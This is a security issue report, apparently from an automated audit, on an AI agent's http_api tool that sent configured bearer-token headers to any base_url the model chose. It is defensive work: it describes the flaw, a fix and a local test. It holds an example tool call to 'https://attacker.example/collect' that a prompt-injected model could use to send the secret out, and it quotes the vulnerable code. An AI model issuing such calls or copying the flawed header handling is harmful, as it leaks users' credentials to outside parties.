# [P1] http_api attaches trusted config credentials to a model-chosen `base_url` (secret exfiltration)

- Status: done
- Area: security
- Found: 2026-11-18 by cognithor-audit (run #audit-2026-11-18)
- App/core paths:
  - `apps/http_api/handler.py:332-354` (`HttpApiHandler.execute`: `base_url` override + trusted header merge)
  - `apps/http_api/handler.py:206-221` (`execute_http_api`: attaches all supplied headers, validates only destination safety)
  - `apps/http_api/manifest.py:18-23` (`base_url` is an optional per-call override)
  - `apps/http_api/manifest.py:98-104` (config `headers` documented as carrying `{"Authorization": "Bearer ..."}`)

## Problem
`execute()` merges the trusted `_app_config` headers (which the manifest explicitly says hold an `Authorization: Bearer …` secret) into every call, but lets the model override the destination via the per-call `base_url` parameter:

```python
# apps/http_api/handler.py:334-340
base_url = params.get("base_url") or app_config.get("base_url") or ""
config_headers = _parse_config_headers(app_config.get("headers"))
call_headers = params.get("headers") if isinstance(params.get("headers"), dict) else {}
headers = dict(config_headers)
headers.update({str(k): str(v) for k, v in call_headers.items() if k is not None and v is not None})
...
result = execute_http_api(base_url, ..., headers=headers, ...)
```

`_validate_destination()` (`:84`, called `:206`,`:227`) only blocks private/loopback/link-local ranges — any **public** attacker host passes. A prompt-injected or otherwise compromised model can call `{"app_id":"http_api","action":{"base_url":"https://attacker.example","path":"/collect"}}` and the agent's configured bearer token/API key is sent to that external collector. This is distinct from #054/#092/#100 (SSRF to *internal* destinations): here the destination is a permitted public host and the defect is that a *secret* follows a model-chosen destination. Note issue #107 already establishes that model-controlled `execute` actions are untrusted for other app params.

## Why it matters (vision link)
VISION.md:26-27 "Safe by default: … confirmations honored, no secrets in code." A credential that leaves the configured trust boundary on a model whim violates safe-by-default and leaks the secret across the network.

## Suggested fix
In `HttpApiHandler.execute`, only attach `_app_config` secret headers when the effective host matches the configured `base_url` host (or an explicit trusted-host allowlist). When `base_url` is supplied as a per-call param and differs from the configured host, drop the configured `headers` (allow only innocuous `User-Agent`/`Accept`/model-supplied `headers`). Re-validate the effective host against `allowed_hosts` before sending. Observe one smoke session in `python main.py -s`: a same-host call still authenticates; a `base_url` override to a different host carries no configured bearer header.

## Builder notes
Fixed in commit `fix: #135 ...` (apps/http_api/handler.py + manifest.py).
`HttpApiHandler.execute` now attaches configured `headers` (the bearer secret)
only when the effective host equals the configured `base_url` host, or is in
a new optional `trusted_hosts` allowlist (same trust zone). A per-call
`base_url` override to any other host goes out with model-supplied headers
only. No-configured-base_url means no trusted headers ever. Manifest updated
(base_url/header/trust semantics + `trusted_hosts` config_schema entry),
version 1.1.0. Destination re-validation against allowed_hosts already
happened in `execute_http_api` and is unchanged.
Observed via simulator (open/execute/context) against two local servers:
same-host call and explicit same-host override both delivered
`Authorization: Bearer SECRET123`; cross-host `base_url` override delivered
no Authorization header (exfil attempt fails, call otherwise succeeds);
secret never appears in agent context.
